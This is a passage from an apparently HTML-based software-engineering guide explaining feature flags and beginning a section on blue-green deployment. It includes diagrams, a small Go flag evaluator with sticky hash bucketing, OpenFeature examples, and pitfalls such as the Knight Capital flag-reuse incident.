<svg viewBox="0 0 780 340" role="img" aria-label="Flag evaluation flow. The evaluation context goes to: flag found? If not, the caller's default is used. Then: flag on? If not, off for everyone (kill switch). Then: does a targeting rule match? If yes, the rule's variant is served. Otherwise: is the user's bucket inside the rollout percentage? If yes, on; if not, off.">
  <defs><marker id="arr-ff-1" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse"><path class="arrowhead" d="M0,0 L10,5 L0,10z"/></marker></defs>
  <rect class="box" x="15" y="125" width="150" height="60" rx="8"/>
  <text x="90" y="150" text-anchor="middle" class="title">Evaluation context</text>
  <text x="90" y="170" text-anchor="middle" class="small">user id + attributes</text>

  <rect class="box accent" x="195" y="133" width="120" height="44" rx="8"/><text x="255" y="160" text-anchor="middle">flag found?</text>
  <rect class="box accent" x="345" y="133" width="120" height="44" rx="8"/><text x="405" y="160" text-anchor="middle">flag on?</text>
  <rect class="box accent" x="495" y="133" width="120" height="44" rx="8"/><text x="555" y="160" text-anchor="middle">rule matches?</text>
  <rect class="box accent" x="645" y="133" width="120" height="44" rx="8"/><text x="705" y="160" text-anchor="middle">in rollout %?</text>

  <path class="line" d="M165 155 H193" marker-end="url(#arr-ff-1)"/>
  <path class="line" d="M315 155 H343" marker-end="url(#arr-ff-1)"/><text x="330" y="146" text-anchor="middle" class="small">yes</text>
  <path class="line" d="M465 155 H493" marker-end="url(#arr-ff-1)"/><text x="480" y="146" text-anchor="middle" class="small">yes</text>
  <path class="line" d="M615 155 H643" marker-end="url(#arr-ff-1)"/><text x="630" y="146" text-anchor="middle" class="small">no</text>

  <rect class="box bad" x="185" y="245" width="140" height="50" rx="8"/>
  <text x="255" y="266" text-anchor="middle">caller's default</text><text x="255" y="284" text-anchor="middle" class="small">service down, typo</text>
  <rect class="box bad" x="335" y="245" width="140" height="50" rx="8"/>
  <text x="405" y="266" text-anchor="middle">off for everyone</text><text x="405" y="284" text-anchor="middle" class="small">kill switch</text>
  <rect class="box muted" x="635" y="245" width="140" height="50" rx="8"/>
  <text x="705" y="266" text-anchor="middle">off</text><text x="705" y="284" text-anchor="middle" class="small">bucket above threshold</text>
  <rect class="box ok" x="485" y="25" width="140" height="50" rx="8"/>
  <text x="555" y="46" text-anchor="middle">rule's variant</text><text x="555" y="64" text-anchor="middle" class="small">e.g. staff get it on</text>
  <rect class="box ok" x="635" y="25" width="140" height="50" rx="8"/>
  <text x="705" y="46" text-anchor="middle">on</text><text x="705" y="64" text-anchor="middle" class="small">bucket below threshold</text>

  <path class="line bad" d="M255 177 V243" marker-end="url(#arr-ff-1)"/><text x="262" y="214" class="small">no</text>
  <path class="line bad" d="M405 177 V243" marker-end="url(#arr-ff-1)"/><text x="412" y="214" class="small">no</text>
  <path class="line ok" d="M555 133 V77" marker-end="url(#arr-ff-1)"/><text x="562" y="108" class="small">yes</text>
  <path class="line ok" d="M705 133 V77" marker-end="url(#arr-ff-1)"/><text x="712" y="108" class="small">yes</text>
  <path class="line" d="M705 177 V243" marker-end="url(#arr-ff-1)"/><text x="712" y="214" class="small">no</text>

  <text x="390" y="326" text-anchor="middle" class="small">bucket = first 4 bytes of sha256("new-checkout/" + userID) mod 10000, so 0..9999; a 10% rollout = buckets 0..999</text>
</svg>
<figcaption>One evaluation. Real products add more steps (prerequisite flags, segments, schedules), but the order is the same idea: kill switch first, explicit targeting next, percentage last, and the caller's default whenever there is no answer.</figcaption>
</figure>

<h3>Four kinds of flag</h3>
<p>Pete Hodgson's article <em>Feature Toggles (aka Feature Flags)</em> on martinfowler.com sorts flags by why they exist. The category decides how long the flag should live and how often it changes, which is what you need to know to manage it:</p>
<table>
  <tr><th>Category</th><th>Used for</th><th>Lifetime</th><th>How dynamic</th><th>Typical owner</th></tr>
  <tr><td><strong>Release</strong></td><td>hide unfinished or unlaunched code; gradual rollout</td><td>short: the article says "a week or two" at most</td><td>mostly static, changed a few times during the rollout</td><td>the team that built the feature</td></tr>
  <tr><td><strong>Experiment</strong></td><td>A/B tests: each user is put in a cohort and sees one variant</td><td>long enough for a statistically significant result</td><td>highly dynamic: decided per user, every request</td><td>product / data team</td></tr>
  <tr><td><strong>Ops</strong></td><td>kill switches, degrading expensive features under load, circuit-breaker-style switches</td><td>mostly short; some kill switches stay for years</td><td>must be changeable "extremely quickly" by operators</td><td>on-call / SRE</td></tr>
  <tr><td><strong>Permissioning</strong></td><td>premium plans, beta programs, internal-only tools</td><td>long: "multiple years"</td><td>very dynamic: decided per user, every request</td><td>product / sales</td></tr>
</table>
<p>A release flag still in the code after a year is a bug; a permission flag is supposed to stay. Tag each flag with its kind and an expected removal date when you create it.</p>

<h3>Percentage rollouts must be sticky</h3>
<p>"Enable for 10% of users" can't mean <code>rand.Float64() &lt; 0.1</code> on each request. A user would see the new checkout on one page load and the old one on the next, and your metrics would mix both experiences. Instead, the SDK <strong>hashes the flag key and the user id</strong> into a bucket from 0 to 9,999 and compares the bucket with the threshold:</p>
<ul>
  <li><strong>Deterministic:</strong> every server, every SDK, every restart computes the same bucket. No shared state is needed.</li>
  <li><strong>Monotonic ramp:</strong> going from 10% to 25% moves the threshold from 1,000 to 2,500. Everyone below 1,000 is still below 2,500, so nobody who already has the feature loses it.</li>
  <li><strong>Independent per flag:</strong> including the flag key in the hash means the 10% for <code>new-checkout</code> isn't the same 10% as for <code>new-search</code>. Otherwise the same unlucky users would be guinea pigs for every rollout.</li>
</ul>

<figure class="diagram">
<svg viewBox="0 0 780 250" role="img" aria-label="Buckets 0 to 9999 on a line. At 10% the first 1000 buckets are on. At 25% the first 2500 are on. user-7 with bucket 447 is on at both. user-3 at 4800 and user-42 at 5893 are off at both.">
  <defs><marker id="arr-ff-2" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse"><path class="arrowhead" d="M0,0 L10,5 L0,10z"/></marker></defs>
  <text x="38" y="94" text-anchor="middle" class="title">10%</text>
  <rect class="box ok" x="70" y="76" width="65" height="26"/>
  <rect class="box muted" x="135" y="76" width="585" height="26"/>
  <text x="117" y="94" text-anchor="middle" class="small">on</text>
  <text x="430" y="94" text-anchor="middle" class="small">off</text>

  <text x="38" y="154" text-anchor="middle" class="title">25%</text>
  <rect class="box ok" x="70" y="136" width="163" height="26"/>
  <rect class="box muted" x="233" y="136" width="487" height="26"/>
  <text x="152" y="154" text-anchor="middle" class="small">on</text>
  <text x="480" y="154" text-anchor="middle" class="small">off</text>

  <path class="line" d="M70 190 H720"/>
  <text x="70" y="208" text-anchor="middle" class="small">0</text>
  <text x="135" y="208" text-anchor="middle" class="small">1000</text>
  <text x="233" y="208" text-anchor="middle" class="small">2500</text>
  <text x="720" y="208" text-anchor="middle" class="small">9999</text>
  <text x="400" y="236" text-anchor="middle" class="small">bucket = hash(flag key + user id) mod 10000</text>

  <path class="line ok dashed" d="M99 40 V184"/>
  <path class="line dashed" d="M382 40 V184"/>
  <path class="line dashed" d="M453 40 V184"/>
  <text x="99" y="32" text-anchor="middle" class="small">user-7: 447</text>
  <text x="372" y="32" text-anchor="end" class="small">user-3: 4800</text>
  <text x="463" y="32" class="small">user-42: 5893</text>
  <path class="line accent" d="M140 126 H228" marker-end="url(#arr-ff-2)"/>
  <text x="184" y="119" text-anchor="middle" class="small">ramp</text>
</svg>
<figcaption>Real bucket values from the Go code below. Ramping from 10% to 25% keeps user-7 on and adds the users between 1,000 and 2,500; nobody flips back to off.</figcaption>
</figure>

<h3>Where the evaluation happens</h3>
<ul>
  <li><strong>Server-side (local evaluation).</strong> Backend SDKs download the rule set, keep it in memory and stream or poll for changes. A check is a function call, not a network call.</li>
  <li><strong>Client-side (remote evaluation).</strong> Browser and mobile SDKs send the context and get back only the <em>evaluated values</em> for that user, so the rules (and any user lists in them) never reach the device.</li>
</ul>
<p>Either way, if the flag service is down, SDKs keep serving the last rules they had, and with no rules at all the call site's default wins.</p>

<h3>OpenFeature: one API, any vendor</h3>
<p><strong>OpenFeature</strong> is a vendor-neutral specification and set of SDKs for flag evaluation. It joined the CNCF as a sandbox project in 2022 and was promoted to <strong>incubating</strong> in late 2023 (announced 19 December 2023). Your code calls the OpenFeature client (<code>BooleanValue</code>, <code>StringValue</code>, …) and a <strong>provider</strong> plugs in the actual backend: a vendor SDK, a file, or <strong>flagd</strong>, OpenFeature's own open-source flag daemon. Switching vendors then means swapping the provider in one place, not editing every <code>if</code>. The spec also standardises the result: value, variant, a <em>reason</em> (<code>TARGETING_MATCH</code>, <code>SPLIT</code>, <code>DISABLED</code>, <code>ERROR</code>, …) and an error code such as <code>FLAG_NOT_FOUND</code>.</p>

<h3>Flag services</h3>
<table>
  <tr><th>Tool</th><th>Model</th><th>Known for</th></tr>
  <tr><td>LaunchDarkly</td><td>commercial SaaS</td><td>mature targeting, many SDKs, streaming updates, audit log, approvals</td></tr>
  <tr><td>Unleash</td><td>open source, self-hosted or hosted</td><td>self-hosting, "activation strategies" for gradual rollout</td></tr>
  <tr><td>Flagsmith</td><td>open source, self-hosted or hosted</td><td>flags plus remote config, per-identity overrides</td></tr>
  <tr><td>GrowthBook</td><td>open core, self-hosted or hosted</td><td>experimentation: statistics on top of your own data warehouse</td></tr>
  <tr><td>ConfigCat</td><td>commercial SaaS</td><td>simple setup, rules evaluated locally from a downloaded config</td></tr>
  <tr><td>flagd</td><td>open source (OpenFeature project)</td><td>flags defined in JSON/YAML files or a Kubernetes CRD, evaluated by a small daemon or in-process</td></tr>
</table>

<h3>The lifecycle, and where flag debt comes from</h3>
<figure class="diagram">
<svg viewBox="0 0 780 236" role="img" aria-label="Flag lifecycle in six steps: deploy dark, staff only, ramp up 1 to 10 to 50 percent, 100 percent on, remove the old code path, delete the flag. Step 1 is the deploy, steps 2 to 4 are the release done without deploys, steps 5 and 6 are cleanup. Skipping cleanup leaves a dead flag and both code paths forever.">
  <defs><marker id="arr-ff-3" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse"><path class="arrowhead" d="M0,0 L10,5 L0,10z"/></marker></defs>
  <rect class="box" x="15" y="30" width="113" height="58" rx="8"/><text x="71" y="54" text-anchor="middle" class="title">Deploy dark</text><text x="71" y="74" text-anchor="middle" class="small">code in prod, off</text>
  <rect class="box accent" x="142" y="30" width="113" height="58" rx="8"/><text x="198" y="54" text-anchor="middle" class="title">Staff only</text><text x="198" y="74" text-anchor="middle" class="small">targeting rule</text>
  <rect class="box accent" x="269" y="30" width="113" height="58" rx="8"/><text x="325" y="54" text-anchor="middle" class="title">Ramp up</text><text x="325" y="74" text-anchor="middle" class="small">1% → 10% → 50%</text>
  <rect class="box ok" x="396" y="30" width="113" height="58" rx="8"/><text x="452" y="54" text-anchor="middle" class="title">100% on</text><text x="452" y="74" text-anchor="middle" class="small">watch for a week</text>
  <rect class="box" x="523" y="30" width="113" height="58" rx="8"/><text x="579" y="54" text-anchor="middle" class="title">Remove path</text><text x="579" y="74" text-anchor="middle" class="small">delete the if/else</text>
  <rect class="box" x="650" y="30" width="113" height="58" rx="8"/><text x="706" y="54" text-anchor="middle" class="title">Delete flag</text><text x="706" y="74" text-anchor="middle" class="small">in the service too</text>
  <path class="line" d="M128 59 H140" marker-end="url(#arr-ff-3)"/>
  <path class="line" d="M255 59 H267" marker-end="url(#arr-ff-3)"/>
  <path class="line" d="M382 59 H394" marker-end="url(#arr-ff-3)"/>
  <path class="line" d="M509 59 H521" marker-end="url(#arr-ff-3)"/>
  <path class="line" d="M636 59 H648" marker-end="url(#arr-ff-3)"/>

  <path class="line" d="M15 112 H128"/><path class="line" d="M15 106 V118 M128 106 V118"/>
  <text x="71" y="134" text-anchor="middle" class="small">deploy</text>
  <path class="line accent" d="M142 112 H509"/><path class="line accent" d="M142 106 V118 M509 106 V118"/>
  <text x="325" y="134" text-anchor="middle" class="small">release: flag flips only, no deploys</text>
  <path class="line" d="M523 112 H763"/><path class="line" d="M523 106 V118 M763 106 V118"/>
  <text x="643" y="134" text-anchor="middle" class="small">cleanup: a normal deploy</text>

  <path class="line bad dashed" d="M452 88 V180 H420" marker-end="url(#arr-ff-3)"/>
  <rect class="box bad" x="100" y="160" width="318" height="62" rx="8"/>
  <text x="259" y="184" text-anchor="middle">skip cleanup = flag debt</text>
  <text x="259" y="204" text-anchor="middle" class="small">dead flag, two code paths, tests for both, forever</text>
  <text x="600" y="190" text-anchor="middle" class="small">ops and permission flags may stay,</text>
  <text x="600" y="206" text-anchor="middle" class="small">but on purpose, with an owner</text>
</svg>
<figcaption>A release flag is temporary scaffolding. Create the cleanup ticket when you create the flag; some teams fail the build when a flag passes its expiry date.</figcaption>
</figure>

<h2>Example</h2>
<p><strong>A minimal evaluator in Go.</strong> It has a kill switch, ordered targeting rules, a sticky percentage split, and a client that returns the caller's default on any provider error. The evaluation logic is small; what vendors sell is everything around it (UI, audit log, streaming updates, SDKs, analytics).</p>
<pre><code>package ff

import (
	"crypto/sha256"
	"encoding/binary"
	"errors"
)

// Context is who is asking. Targeting rules match on its attributes.
type Context struct {
	UserID string
	Attrs  map[string]string
}

// Rule: if Attrs[Attr] == Value, the user gets Serve, before any rollout.
type Rule struct {
	Attr, Value string
	Serve       bool
}

type Flag struct {
	Key     string
	On      bool    // kill switch: false = off for everyone, rules included
	Rules   []Rule  // checked in order, first match wins
	Percent float64 // 0..100, share of everyone else that gets true
}

// Bucket maps (flag key, user id) to 0..9999. Same inputs, same bucket on
// every server and every restart: that is what makes a rollout sticky.
// Hashing the flag key too gives each flag an independent 10% of users.
func Bucket(flagKey, userID string) int {
	h := sha256.Sum256([]byte(flagKey + "/" + userID))
	return int(binary.BigEndian.Uint32(h[:4]) % 10000)
}

func (f Flag) Evaluate(c Context) (bool, string) {
	if !f.On {
		return false, "KILLED"
	}
	for _, r := range f.Rules {
		if c.Attrs[r.Attr] == r.Value {
			return r.Serve, "TARGETING_MATCH"
		}
	}
	// A user is in when their bucket is below the threshold. Raising the
	// percentage only adds buckets, so everyone already in stays in.
	if Bucket(f.Key, c.UserID) &lt; int(f.Percent*100) {
		return true, "SPLIT"
	}
	return false, "SPLIT"
}

// Provider is wherever flag definitions live: a vendor SDK, a file, flagd.
type Provider interface {
	Flag(key string) (Flag, error)
}

var ErrUnavailable = errors.New("flag service unavailable")

type Client struct{ P Provider }

// Bool never fails: any provider problem returns the caller's default.
// The default is chosen at the call site, so pick the safe one.
func (c Client) Bool(key string, ctx Context, def bool) (bool, string) {
	f, err := c.P.Flag(key)
	if err != nil {
		return def, "DEFAULT (" + err.Error() + ")"
	}
	return f.Evaluate(ctx)
}</code></pre>

<p><strong>Rollout, ramp and kill switch</strong>, as an <code>Example</code> test over 10,000 synthetic users (<code>users(n)</code> makes <code>user-0</code> … <code>user-9999</code>; <code>enabled</code> returns the set evaluated to true):</p>
<pre><code>func Example_rollout() {
	us := users(10000)
	f := Flag{Key: "new-checkout", On: true, Percent: 10}
	at10 := enabled(f, us)
	fmt.Println("10% rollout:", len(at10), "of 10000 enabled")

	f.Percent = 25
	at25 := enabled(f, us)
	kept := 0
	for id := range at10 {
		if at25[id] {
			kept++
		}
	}
	fmt.Println("25% rollout:", len(at25), "enabled; still in from the 10%:", kept, "of", len(at10))

	other := enabled(Flag{Key: "new-search", On: true, Percent: 10}, us)
	both := 0
	for id := range at10 {
		if other[id] {
			both++
		}
	}
	fmt.Println("users in both 10% rollouts (new-checkout, new-search):", both)

	f.On = false
	fmt.Println("kill switch:", len(enabled(f, us)), "enabled")
}</code></pre>
<p>Real output, pinned in the test:</p>
<pre><code>10% rollout: 1025 of 10000 enabled
25% rollout: 2533 enabled; still in from the 10%: 1025 of 1025
users in both 10% rollouts (new-checkout, new-search): 92
kill switch: 0 enabled</code></pre>
<p>1,025 is about 10% (a hash split is statistically even, not exact). After the ramp, all 1,025 original users are still in. The overlap between two independent 10% rollouts is 92, close to the 100 (1% of 10,000) you'd expect from independent hashes. The kill switch wins over everything.</p>

<p><strong>Targeting and defaults.</strong> <code>Example_client</code> calls <code>client.Bool(key, ctx, false)</code> for user-42 with and without a <code>group=staff</code> attribute (a rule serves staff <code>true</code>), with a mistyped key, and against a provider that always returns <code>ErrUnavailable</code>. Real output:</p>
<pre><code>staff, targeting rule  -&gt; true  TARGETING_MATCH
same user, no rule     -&gt; false SPLIT
typo in flag key       -&gt; false DEFAULT (flag "new-chekout" not found)
flag service down      -&gt; false DEFAULT (flag service unavailable)</code></pre>
<p>A typo doesn't crash anything, it just quietly serves the default. That's the right failure mode, but it means a misspelled key can leave a feature "off" for weeks without anyone noticing. Log or count evaluations that end in <code>DEFAULT</code>/<code>ERROR</code>.</p>

<p><strong>The same thing through OpenFeature.</strong> The application code talks only to <code>openfeature.NewClient</code>; the in-memory provider (from <code>github.com/open-feature/go-sdk</code> v1.20.0) stands in for a real vendor, and reuses our <code>Bucket</code> for the split:</p>
<pre><code>func Example_openFeature() {
	// Our sticky 10% split, plugged into the in-memory provider.
	split := func(f memprovider.InMemoryFlag, c openfeature.FlattenedContext) (any, openfeature.ProviderResolutionDetail) {
		id, _ := c[openfeature.TargetingKey].(string)
		v := "off"
		if ff.Bucket(f.Key, id) &lt; 1000 {
			v = "on"
		}
		return f.Variants[v], openfeature.ProviderResolutionDetail{Reason: openfeature.SplitReason, Variant: v}
	}
	err := openfeature.SetProviderAndWait(memprovider.NewInMemoryProvider(map[string]memprovider.InMemoryFlag{
		"new-checkout": {
			Key: "new-checkout", State: memprovider.Enabled, DefaultVariant: "off",
			Variants:         map[string]any{"on": true, "off": false},
			ContextEvaluator: &amp;split,
		},
	}))
	if err != nil {
		panic(err)
	}

	// Application code only sees the vendor-neutral client.
	client := openfeature.NewClient("checkout-service")
	ctx := context.Background()
	for _, c := range []struct{ flag, user string }{
		{"new-checkout", "user-7"},
		{"new-checkout", "user-42"},
		{"no-such-flag", "user-7"},
	} {
		d, err := client.BooleanValueDetails(ctx, c.flag, false, openfeature.NewEvaluationContext(c.user, nil))
		fmt.Printf("%-13s %-8s value=%-5v variant=%-3s reason=%s err=%v&#92;n",
			c.flag, c.user, d.Value, d.Variant, d.Reason, err)
	}
}</code></pre>
<pre><code>new-checkout  user-7   value=true  variant=on  reason=SPLIT err=&lt;nil&gt;
new-checkout  user-42  value=false variant=off reason=SPLIT err=&lt;nil&gt;
no-such-flag  user-7   value=false variant=    reason=ERROR err=error code: FLAG_NOT_FOUND: flag for key no-such-flag not found</code></pre>
<p>Swapping the in-memory provider for a vendor's or flagd's provider changes the <code>SetProviderAndWait</code> line, not the call sites. All three examples pass <code>go vet</code> and <code>go test -race</code>.</p>

<p><strong>Real-world scenario (hypothetical numbers).</strong> A shop with 2 million daily users rewrites checkout. The code ships behind <code>new-checkout</code>, off, on Monday. On Tuesday staff get it via a targeting rule. On Wednesday it goes to 1% (about 20,000 users a day); the checkout dashboard is split by flag variant. At 5% on Thursday the new path's payment error rate is 1.8% against 0.4% on the old path. On-call turns the flag off: about 10 seconds for the SDKs to pick it up, against roughly 15 minutes to build and roll back a deploy. At a peak of 1,400 checkouts a minute, 5% is 70 a minute on the new path: over a 15-minute rollback that is about 1,000 checkouts and roughly 15 extra failed payments (1.8% vs 0.4%). Had the bug been found at 50%, the same 15 minutes would cost about 150. The fix ships, the ramp resumes, and two weeks after 100% the old path and the flag are deleted.</p>

<h2>Trade-offs &amp; pitfalls</h2>
<ul>
  <li><strong>Flag debt.</strong> Every flag doubles the code paths it touches. Ten live flags in one area means up to 1,024 combinations, most of them never tested. Release flags that are "done" but still in the code are the most common kind of debt. Give every flag an owner and an expiry date, and delete it in a normal deploy.</li>
  <li><strong>Repurposing an old flag.</strong> On 1 August 2012, Knight Capital deployed new trading code that reused a flag formerly used to activate an old, unused feature called "Power Peg". According to the SEC's order, the new code reached only seven of eight servers. On the eighth, orders carrying the repurposed flag ran the old Power Peg code, which sent millions of orders in about 45 minutes: over 4 million executions in 154 stocks, more than 397 million shares. Knight lost over $460 million. Never give an old flag a new meaning; delete dead flags and dead code, and create a new flag with a new name.</li>
  <li><strong>The wrong default.</strong> The default is what everyone gets when the flag service, the network or the key fails. For a new feature that is usually <code>false</code>; for a kill switch guarding an existing feature, "off" must mean "keep working". Decide per call site, and test the default path.</li>
  <li><strong>The flag service on the hot path.</strong> A remote call per evaluation adds latency to every request and turns the flag vendor's outage into yours. Use SDKs that evaluate locally from cached rules, and initialise them at startup with a timeout so a slow flag service doesn't block your service from starting.</li>
  <li><strong>Wrong bucketing key.</strong> A random value or session id makes users flip between variants; a user id on a mostly logged-out page puts every anonymous visitor in one bucket. Pick the key (user, account, device) on purpose.</li>
  <li><strong>Flags as a config dump.</strong> Timeouts and URLs moved into the flag tool lose code review and type checking. Keep config in config.</li>
  <li><strong>Unaudited flips.</strong> A flag flip is a production change with none of the checks CI runs. Record who changed what and when, require approval for sensitive flags, and annotate dashboards so a metric jump can be matched to the flip.</li>
  <li><strong>Data written behind a flag.</strong> Turning a flag off stops new writes in the new format. It does not convert rows already written. If the old code can't read them, the off switch can make things worse (see <a href="#rollbacks">Rollbacks</a>).</li>
</ul>

<div class="callout tip"><strong>Key takeaways</strong>
<ul>
  <li>Flags separate deploy (code in production) from release (users see it), and give you an off switch that works in seconds.</li>
  <li>Percentage rollouts hash the flag key and a stable user id into a bucket, so they are sticky across servers and ramps.</li>
  <li>Know the flag's kind (release, experiment, ops, permission); release flags should be deleted within weeks.</li>
  <li>Evaluate locally, pick safe defaults, use a vendor-neutral API like OpenFeature, and never reuse an old flag for a new meaning.</li>
</ul></div>

<p><strong>Related:</strong> <a href="#ci-cd">CI/CD</a> · <a href="#canary-releases">Canary Releases</a> · <a href="#rollbacks">Rollbacks</a> · <a href="#blue-green-deployment">Blue-Green Deployment</a> · <a href="#metrics">Metrics</a> · <a href="#real-world-release-pipeline">Real-World Release Pipeline</a></p>
`;
CONTENT["blue-green-deployment"] = `
<p class="tldr"><strong>TL;DR</strong>: Blue-green deployment runs two complete production environments. One (say blue) serves all traffic; you deploy the new version to the other (green), test it there, then move all traffic to green in one step at the router. If green misbehaves, you move it back just as fast, because blue is still running. Like a stage with two sets: the audience sees one while the crew builds the next one behind the curtain.</p>

<h2>The problem it solves</h2>
<p>A <a href="#rolling-deployments">rolling update</a> changes the running fleet in place: for minutes, old and new versions share traffic, and undoing it is another slow rollout. Blue-green separates <em>installing</em> a release from <em>exposing</em> it. The new version is fully started, warmed and checked while it gets no user traffic, the cut-over takes seconds, and rollback is the same switch in reverse. Martin Fowler described the pattern in 2010; its key promise is a fast, boring rollback.</p>

<h2>How it works</h2>
<ol>
  <li><strong>Deploy to the idle stack.</strong> Green gets the new version at full production size. Blue keeps serving.</li>
  <li><strong>Test green in production conditions</strong>: same network, same database, same config, through a private route (a preview Service, an internal host name, a header). Smoke tests run here, before any user sees it.</li>
  <li><strong>Switch the router.</strong> One atomic change moves new traffic: a Kubernetes Service selector, a load balancer listener pointing at another target group, an ingress backend, or a DNS record.</li>
  <li><strong>Watch, then keep blue around.</strong> If errors climb, switch back. Once you trust green, drain blue and scale it down (or keep it as the target for the next release: the colours swap roles every time).</li>
</ol>
<figure class="diagram">
<svg viewBox="0 0 780 330" role="img" aria-label="Before the switch the Service selects blue pods running v1 while green v2 is reachable only through a preview Service for smoke tests. After the switch the same Service selects green; blue stays running for an instant switch back. Both stacks share one database.">
  <defs><marker id="arr-bg-1" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse"><path class="arrowhead" d="M0,0 L10,5 L0,10z"/></marker></defs>
  <text x="185" y="22" text-anchor="middle" class="title">before the switch</text>
  <rect class="box" x="80" y="34" width="120" height="32" rx="6"/><text x="140" y="55" text-anchor="middle">users</text>
  <path class="line" d="M140 66 V88" marker-end="url(#arr-bg-1)"/>
  <rect class="box" x="60" y="90" width="160" height="46" rx="6"/>
  <text x="140" y="109" text-anchor="middle">Service shop</text>
  <text x="140" y="127" text-anchor="middle" class="small">selector: slot=blue</text>
  <path class="line" d="M140 136 L90 178" marker-end="url(#arr-bg-1)"/>
  <rect class="box" x="10" y="180" width="160" height="58" rx="8"/>
  <text x="90" y="203" text-anchor="middle" class="title">blue: v1 × 2</text>
  <text x="90" y="224" text-anchor="middle" class="small">LIVE</text>
  <path class="line dashed" d="M90 238 L185 272"/>
  <rect class="box ok" x="200" y="180" width="160" height="58" rx="8"/>
  <text x="280" y="203" text-anchor="middle" class="title">green: v2 × 2</text>
  <text x="280" y="224" text-anchor="middle" class="small">idle</text>
  <path class="line dashed" d="M280 238 L185 272"/>
  <rect class="box muted" x="100" y="274" width="170" height="40" rx="6"/>
  <text x="185" y="299" text-anchor="middle">shared database</text>
  <rect class="box muted" x="238" y="90" width="125" height="46" rx="6"/>
  <text x="300" y="109" text-anchor="middle" class="small">shop-preview</text>
  <text x="300" y="126" text-anchor="middle" class="small">smoke tests only</text>
  <path class="line dashed" d="M300 136 V178" marker-end="url(#arr-bg-1)"/>
  <text x="585" y="22" text-anchor="middle" class="title">after the switch</text>
  <rect class="box" x="480" y="34" width="120" height="32" rx="6"/><text x="540" y="55" text-anchor="middle">users</text>
  <path class="line" d="M540 66 V88" marker-end="url(#arr-bg-1)"/>
  <rect class="box" x="460" y="90" width="160" height="46" rx="6"/>
  <text x="540" y="109" text-anchor="middle">Service shop</text>
  <text x="540" y="127" text-anchor="middle" class="small">selector: slot=green</text>
  <path class="line" d="M540 136 L680 178" marker-end="url(#arr-bg-1)"/>
  <rect class="box" x="410" y="180" width="160" height="58" rx="8"/>
  <text x="490" y="203" text-anchor="middle" class="title">blue: v1 × 2</text>
  <text x="490" y="224" text-anchor="middle" class="small">idle</text>
  <path class="line dashed" d="M490 238 L585 272"/>
  <rect class="box ok" x="600" y="180" width="160" height="58" rx="8"/>
  <text x="680" y="203" text-anchor="middle" class="title">green: v2 × 2</text>
  <text x="680" y="224" text-anchor="middle" class="small">LIVE</text>
  <path class="line dashed" d="M680 238 L585 272"/>
  <rect class="box muted" x="500" y="274" width="170" height="40" rx="6"/>
  <text x="585" y="299" text-anchor="middle">shared database</text>
  <text x="490" y="160" text-anchor="middle" class="small">blue kept warm for switch back</text>
  <path class="line dashed" d="M390 20 V320"/>
</svg>
<figcaption>The switch is one field: <code>selector.slot</code> on the live Service. Nothing is restarted, so switching back is just as fast.</figcaption>
</figure>

<p><strong>Where the switch lives</strong> decides how instant it is:</p>
<ul>
  <li><strong>Kubernetes Service selector</strong> (our demo): endpoints change in about a second for <em>new</em> connections. Existing TCP connections stay on the pod they were opened to.</li>
  <li><strong>Load balancer</strong>: point a listener rule at the green target group. AWS ALB has supported weighted target groups since November 2019, so the same mechanism can also shift 10% first (that is a canary). Old connections finish under the deregistration delay.</li>
  <li><strong>Ingress / service mesh / Gateway API</strong>: change the backend or route weights; same caveats about open connections.</li>
  <li><strong>DNS</strong>: change the record to green's address. Slowest and least predictable: resolvers and clients cache answers for up to the TTL, and some clients cache longer than the TTL says. Lower the TTL well before the release, and expect a tail of traffic on blue anyway.</li>
</ul>

<p><strong>The database is shared.</strong> Blue and green are two copies of the stateless tier; there is usually one database. Before the switch blue writes to it while green is being tested; after a switch back, blue reads what green wrote. So the schema must work for <em>both</em> versions at once: add columns and tables first (expand), switch, and drop old columns only in a later release (contract). Fowler's advice is the same: separate schema changes from application upgrades (<a href="#database-migrations">database migrations</a>, <a href="#schema-versioning">schema versioning</a>).</p>

<figure class="diagram">
<svg viewBox="0 0 780 200" role="img" aria-label="Blue-green release steps: deploy green while blue is live, smoke test green through a preview route, switch the router, watch metrics with blue still running so a switch back takes seconds, then drain and retire blue, which becomes the target of the next release.">
  <defs><marker id="arr-bg-2" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse"><path class="arrowhead" d="M0,0 L10,5 L0,10z"/></marker></defs>
  <rect class="box" x="10" y="60" width="132" height="60" rx="8"/>
  <text x="76" y="84" text-anchor="middle" class="title">1. deploy</text>
  <text x="76" y="104" text-anchor="middle" class="small">green gets v2</text>
  <rect class="box" x="166" y="60" width="132" height="60" rx="8"/>
  <text x="232" y="84" text-anchor="middle" class="title">2. smoke test</text>
  <text x="232" y="104" text-anchor="middle" class="small">via preview route</text>
  <rect class="box accent" x="322" y="60" width="132" height="60" rx="8"/>
  <text x="388" y="84" text-anchor="middle" class="title">3. switch</text>
  <text x="388" y="104" text-anchor="middle" class="small">router → green</text>
  <rect class="box ok" x="478" y="60" width="132" height="60" rx="8"/>
  <text x="544" y="84" text-anchor="middle" class="title">4. watch</text>
  <text x="544" y="104" text-anchor="middle" class="small">blue still running</text>
  <rect class="box muted" x="634" y="60" width="136" height="60" rx="8"/>
  <text x="702" y="84" text-anchor="middle" class="title">5. retire blue</text>
  <text x="702" y="104" text-anchor="middle" class="small">drain, scale down</text>
  <path class="line" d="M142 90 H164" marker-end="url(#arr-bg-2)"/>
  <path class="line" d="M298 90 H320" marker-end="url(#arr-bg-2)"/>
  <path class="line" d="M454 90 H476" marker-end="url(#arr-bg-2)"/>
  <path class="line" d="M610 90 H632" marker-end="url(#arr-bg-2)"/>
  <path class="line bad" d="M544 120 V150 H388 V122" marker-end="url(#arr-bg-2)"/>
  <text x="466" y="168" text-anchor="middle" class="small">errors? switch back: seconds</text>
  <path class="line bad dashed" d="M232 60 V36 H76 V58" marker-end="url(#arr-bg-2)"/>
  <text x="154" y="28" text-anchor="middle" class="small">smoke fails: fix, redeploy</text>
  <text x="390" y="194" text-anchor="middle" class="small">2× capacity from step 1 until step 5; users only ever see one version at a time</text>
</svg>
<figcaption>Before step 3 a failure costs nothing; between 3 and 5 it costs one switch. After step 5, rollback means redeploying: keep blue until you trust green.</figcaption>
</figure>

